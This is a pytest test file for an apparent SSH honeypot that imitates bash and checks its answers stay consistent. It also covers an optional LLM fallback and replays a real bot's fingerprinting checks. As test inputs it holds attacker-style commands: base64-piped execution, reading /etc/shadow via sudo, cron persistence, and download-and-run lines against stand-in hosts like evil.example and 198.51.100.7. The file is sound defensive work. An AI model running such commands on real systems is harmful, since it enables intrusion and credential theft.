"""The fake shell must answer like bash, and every command must tell the same story."""

import pytest

from conftest import Session
from mirage import llm, machine
from mirage.persona import motd


# ---------- lines, pipes, redirects ----------
@pytest.mark.parametrize("line, expected", [
    ("cd /tmp && pwd", "/tmp\n"),
    ("cd /tmp | id -u; pwd", "0\n/root\n"),
    ("(cd /tmp; pwd); pwd", "/tmp\n/root\n"),
    ("cat nofile && echo yes || echo no", "cat: nofile: No such file or directory\nno\n"),
    ("nosuch; echo $?", "-bash: nosuch: command not found\n127\n"),
    ("echo hi > a 2>&1; cat < a; wc -l a", "hi\n1 a\n"),
    ("ls /nope 2>/dev/null; echo $?", "2\n"),
    ("ls /nope 2>&1 | wc -l", "1\n"),
    ("echo x > /no/dir", "-bash: /no/dir: No such file or directory\n"),
    ('echo "I am $(whoami) in `pwd`"', "I am root in /root\n"),
    ("A=5 B=6; echo $A$B", "56\n"),
    ("export X='a b'; echo $X", "a b\n"),
    ('echo "cost: \\$5 > 3"', "cost: $5 > 3\n"),
    ("echo aWQgLXUK | base64 -d | bash", "0\n"),
    ('bash -c "id -u; pwd"', "0\n/root\n"),
    ("printf 'id -u\\n' > s.sh; ./s.sh; chmod +x s.sh; ./s.sh", "-bash: ./s.sh: Permission denied\n0\n"),
    ("/bin/ls /home", "admin  deploy\n"),
    ('echo -e "\\x6f\\x6b"', "ok\n"),
    ("/bin/busybox MIRAI", "MIRAI: applet not found\n"),
    ("echo a > f1; echo b > f2; cat f*", "a\nb\n"),
    ('echo "*" \'?\'', "* ?\n"),
    ("exit 3; id", ""),
])
def test_answers_like_bash(root, line, expected):
    assert root.type(line) == expected


def test_exit_ends_the_session(root):
    root.type("exit 3")
    assert root.shell.finished and root.shell.last_code == 3


def test_prompt_follows_the_folder(root):
    assert root.shell.prompt() == "root@prod-db-01:~# "
    root.type("mkdir /rootkit; cd /rootkit")
    assert root.shell.prompt() == "root@prod-db-01:/rootkit# "


def test_errors_look_different_without_a_terminal(cfg):
    assert Session(cfg, interactive=False).type("foo") == "bash: line 1: foo: command not found\n"


# ---------- files ----------
def test_files_stay_where_the_attacker_put_them(root):
    root.type("mkdir -p /tmp/.x/y && cd /tmp/.x && echo hello > y/a.txt", "cp -r y z; mv z/a.txt b.txt; rm -rf y")
    assert root.type("find .") == ".\n./b.txt\n./z\n"
    assert root.type("cat b.txt") == "hello\n"


def test_ls_counts_agree_with_wc(root):
    names = root.type("ls /etc | cat").splitlines()
    assert root.type("ls /etc | wc -l") == f"{len(names)}\n"
    size = root.type("wc -c < /etc/passwd").strip()
    assert f" {size} " in root.type("ls -l /etc/passwd")


def test_chmod_changes_the_mode(root):
    root.type("touch a; chmod 750 a")
    assert root.type("ls -l a").startswith("-rwxr-x---")
    root.type("chmod go=,u-x a")
    assert root.type("ls -l a").startswith("-rw-------")


def test_rm_refuses_to_delete_everything(root):
    assert "dangerous" in root.type("rm -rf /")
    assert root.type("ls / | wc -l") != "0\n"


def test_normal_user_cannot_read_secrets_but_sudo_can(admin):
    assert admin.type("cat /etc/shadow") == "cat: /etc/shadow: Permission denied\n"
    assert admin.type("cat /root/notes.txt") == "cat: /root/notes.txt: Permission denied\n"  # closed folder above it
    assert admin.type("sudo head -1 /etc/shadow").startswith("root:$6$")
    assert admin.type("whoami") == "admin\n"
    assert admin.type("sudo su -", "whoami; pwd") == "root\n/root\n"


def test_crontab_remembers_the_job(root):
    root.type('(crontab -l 2>/dev/null; echo "* * * * * /tmp/x") | crontab -')
    assert root.type("crontab -l") == "* * * * * /tmp/x\n"


# ---------- text tools ----------
@pytest.mark.parametrize("line, expected", [
    ("cat /proc/cpuinfo | grep name | wc -l", "4\n"),
    ("grep -c ^root: /etc/passwd", "1\n"),
    ("grep -E '(/home/admin|/home/deploy)' /etc/passwd | cut -d: -f1,3", "admin:1000\ndeploy:1001\n"),
    ("grep 'ad.*bash$' /etc/passwd | cut -d: -f1", "admin\n"),
    ("grep -v nologin /etc/passwd | grep -vc false", "4\n"),
    ("ps aux | grep '[m]ysqld' | awk '{print $2}'", "934\n"),
    ("head -1 /etc/passwd", "root:x:0:0:root:/root:/bin/bash\n"),
    ("tail -n +36 /etc/passwd | awk -F: '{print $1, $NF}'", "deploy /bin/bash\n"),
    ("printf 'b\\na\\nb\\n' | sort | uniq -c", "      1 a\n      2 b\n"),
    ("printf '10\\n9\\n' | sort -n", "9\n10\n"),
    ("df -h | head -n 3 | awk 'FNR == 3 {print $2;}'", "78G\n"),
    # + * ? as bots write them (ls /proc | grep -E '^[0-9]+$' counts the processes)
    ("echo 12 | grep -E '^[0-9]+$'", "12\n"),
    ("printf 'a1\\n22\\nb\\n' | grep -cE '^[[:digit:]]+$'", "1\n"),
    ("printf 'color\\ncolour\\ncolouur\\n' | grep -E '^colou?r$'", "color\ncolour\n"),
    ("printf 'ab\\naab\\nb\\na+b\\n' | grep 'a\\+b'", "ab\naab\n"),
    ("printf 'a+b\\nab\\n' | grep -F 'a+b'", "a+b\n"),
    ("printf 'x1\\nxy\\n' | grep -vE 'x[^0-9]*$'", "x1\n"),
    ("printf 'h1\\nh2\\na\\nb\\n' | awk 'NR>2 {c++} END {print c+0}'", "2\n"),
    ("printf 'a\\nb\\n' | awk 'END { print NR }'", "2\n"),
    ("printf 'a\\n' | awk 'NR>5 {n++} END {print n}'", "\n"),
])
def test_text_tools(root, line, expected):
    assert root.type(line) == expected


# ---------- one story ----------
def test_all_numbers_agree(root):
    welcome = motd(root.shell.state.now)
    assert f"{100 * machine.MEM_USED // machine.MEM_TOTAL}%" in welcome
    shown = len(root.type("ps aux").splitlines()) - 2  # without the title and `ps` itself
    assert f"Processes:             {shown}\n" in welcome
    assert root.type("free -k | grep Mem | awk '{print $2}'").strip() in root.type("grep MemTotal /proc/meminfo")
    assert root.type("uname -r").strip() in root.type("cat /proc/version")
    assert root.type("hostname") == root.type("cat /etc/hostname")


def test_w_shows_the_address_of_the_attacker(root):
    assert "203.0.113.9" in root.type("w")


def test_which_agrees_with_the_shell(root):
    assert root.type("which wget") == "/usr/bin/wget\n"
    root.type("rm /usr/bin/wget")
    assert root.type("wget http://198.51.100.7/x") == "-bash: wget: command not found\n"


# ---------- downloads ----------
def test_download_is_logged_but_never_happens(root, monkeypatch):
    def no_network(*args, **kwargs):
        raise AssertionError("the honeypot tried to use the network")

    monkeypatch.setattr("socket.socket.connect", no_network)
    monkeypatch.setattr("socket.getaddrinfo", no_network)
    screen = root.type("cd /tmp && wget http://evil.example/bot.sh; chmod 777 bot.sh; ./bot.sh; ls -l bot.sh")
    assert "‘bot.sh’ saved" in screen and "-rwxrwxrwx 1 root root" in screen
    root.type("curl -sO http://198.51.100.7:8080/x.arm7", "wget -q -O- http://198.51.100.7/a | sh")
    assert [event["url"] for event in root.events("download")] == [
        "http://evil.example/bot.sh", "http://198.51.100.7:8080/x.arm7", "http://198.51.100.7/a"]


# ---------- the optional LLM ----------
@pytest.fixture
def with_llm(cfg):
    from dataclasses import replace
    return Session(replace(cfg, llm_enabled=True))


def test_llm_answers_only_unknown_commands(with_llm, monkeypatch):
    asked = []

    async def chat(cfg, messages):
        asked.append(messages[-1]["content"])
        return "line one\nline two"

    monkeypatch.setattr(llm, "chat", chat)
    assert with_llm.type("ls /home") == "admin  deploy\n"
    assert with_llm.type("docker ps | wc -l") == "2\n"
    assert with_llm.type("docker ps") == "line one\nline two\n"
    assert asked == ["docker ps"]  # the second answer came from the cache


def test_llm_failure_is_not_remembered(with_llm, monkeypatch):
    answers = iter([llm.LLMError("timeout"), "fine"])

    async def chat(cfg, messages):
        answer = next(answers)
        if isinstance(answer, Exception):
            raise answer
        return answer

    monkeypatch.setattr(llm, "chat", chat)
    assert with_llm.type("docker ps") == "-bash: docker: command not found\n"
    assert with_llm.type("docker ps") == "fine\n"


def test_llm_is_never_asked_when_it_is_off(root, monkeypatch):
    async def chat(cfg, messages):
        raise AssertionError("the LLM is off")

    monkeypatch.setattr(llm, "chat", chat)
    assert root.type("docker ps") == "-bash: docker: command not found\n"
    assert root.events("output")[0]["unknown"] == ["docker"]


def test_mkdir_p_makes_every_missing_folder_or_none(root, admin):
    root.type("mkdir -p /tmp/a/b/c; echo x > /tmp/file")
    assert root.type("find /tmp/a") == "/tmp/a\n/tmp/a/b\n/tmp/a/b/c\n"
    assert root.type("mkdir -p /tmp/a/b/c") == ""
    assert "Not a directory" in root.type("mkdir -p /tmp/file/b/c")
    assert "No such file or directory" in root.type("mkdir /tmp/no/b")
    assert "No space left on device" in root.type("mkdir -p /tmp/deep" + "/a" * 1500)
    assert root.type("ls -d /tmp/deep").startswith("ls: cannot access")
    assert "Permission denied" in admin.type("mkdir -p /etc/a/b")
    assert admin.type("mkdir -p /tmp/mine/b; ls /tmp/mine") == "b\n"


# ---------- the checks a real bot ran on us on 2026-12-14, word for word ----------
BOT = "check_471dc2f4c7b551d756e545fd3c371c27"


def as_bot_sends(script: str) -> str:
    """The bot wraps every check in sh -c '...' and escapes its own quotes like this."""
    return "sh -c '" + script.replace("'", "'\"'\"'") + "'"


@pytest.mark.parametrize("script, expected", [
    (f"printf '\\n%s|%s\\n' '{BOT}_small_math' \"$((260*359+67))\"", f"\n{BOT}_small_math|93407\n"),
    (f"set -- '{BOT}_arg1' '{BOT}_arg2'; printf '\\n%s|%s\\n' '{BOT}_small_positional' \"$#|$1|$2\"",
     f"\n{BOT}_small_positional|2|{BOT}_arg1|{BOT}_arg2\n"),
    (f"f_{BOT}() {{ printf '\\n%s|%s\\n' '{BOT}_small_function' \"$1|$#\"; }}; f_{BOT} '{BOT}_function_value'",
     f"\n{BOT}_small_function|{BOT}_function_value|1\n"),
])
def test_passes_the_checks_of_a_real_bot(root, script, expected):
    assert root.type(as_bot_sends(script)) == expected


def test_every_new_shell_has_its_own_pid(root):
    me = int(root.type("echo $$"))
    first, second = (int(root.type(as_bot_sends("printf '%s' \"$$\""))) for _ in range(2))
    assert me < first < second
    assert root.type("echo $$; (echo $$)") == f"{me}\n{me}\n"  # a subshell keeps $$, as in bash
    assert f"{me} pts/0" in root.type("ps")
    assert root.type("ps").splitlines()[-1] != root.type("ps").splitlines()[-1]  # ps itself is a new process


# ---------- arithmetic ----------
@pytest.mark.parametrize("line, expected", [
    ("echo $((2+3)) \"$((2*3))\" '$((1+1))'", "5 6 $((1+1))\n"),
    ("echo $((7/2)) $((-7/2)) $((-7%3)) $((2**10)) $((1<<3|1)) $(( (1+2)*3 ))", "3 -3 -1 1024 9 9\n"),
    ("echo $((3>2)) $((3==2)) $((!0)) $((~0)) $((5&3)) $((5^3)) $((1&&0)) $((0||2))", "1 0 1 -1 1 6 0 1\n"),
    ("X=5; echo $((X*2)) $(($X+1)) $((NOPE+1))", "10 6 1\n"),
    ("echo $((010)) $((0x1f))", "8 31\n"),
    ("echo $((9223372036854775807+1))", "-9223372036854775808\n"),
    ("echo $((2**64)) $((3**-1))", "-bash: 3**-1: exponent less than 0 (error token is \"1\")\n"),
    ("echo $((1/0)); echo $?", "-bash: 1/0: division by 0 (error token is \"0\")\n1\n"),
    ("echo $((1+))", "-bash: 1+: syntax error: operand expected (error token is \"+\")\n"),
])
def test_counts_like_bash(root, line, expected):
    assert root.type(line) == expected


# ---------- $1, $#, set --, shift ----------
@pytest.mark.parametrize("line, expected", [
    ("set -- a b c; echo $# $2 \"$@\"; shift; echo $1 $#", "3 b a b c\nb 2\n"),
    ("echo \"[$1]\" $# $0", "[] 0 -bash\n"),
    ("sh -c 'echo $0 $1 $#' zero one", "zero one 1\n"),
    ("printf 'echo $0 $2\\n' > s.sh; bash s.sh a b", "s.sh b\n"),
    ("set -e; echo $#", "0\n"),
])
def test_positional_parameters(root, line, expected):
    assert root.type(line) == expected


def test_a_child_shell_cannot_change_ours(root):
    assert root.type("bash -c 'cd /tmp; export Z=1; exit 4'; echo $? $Z; pwd") == "4\n/root\n"
    assert not root.shell.finished


# ---------- functions ----------
@pytest.mark.parametrize("line, expected", [
    ('greet() { echo "hi $1"; }; greet bob; greet', "hi bob\nhi \n"),  # bash keeps the space
    ("function two { echo $#; }; two a b; function three() { echo 3; }; three", "2\n3\n"),
    ("set -- out; f() { echo $1; }; f in; echo $1", "in\nout\n"),
    ("echo '}'; f() { echo '{ }'; }; f", "}\n{ }\n"),
    ("(g() { echo x; }); g", "-bash: g: command not found\n"),
    ("f() { f; }; f; echo ok", "ok\n"),
])
def test_functions(root, line, expected):
    assert root.type(line) == expected


def test_functions_live_until_the_session_ends(root):
    assert root.type("hello() { echo hello; }", "hello") == "hello\n"
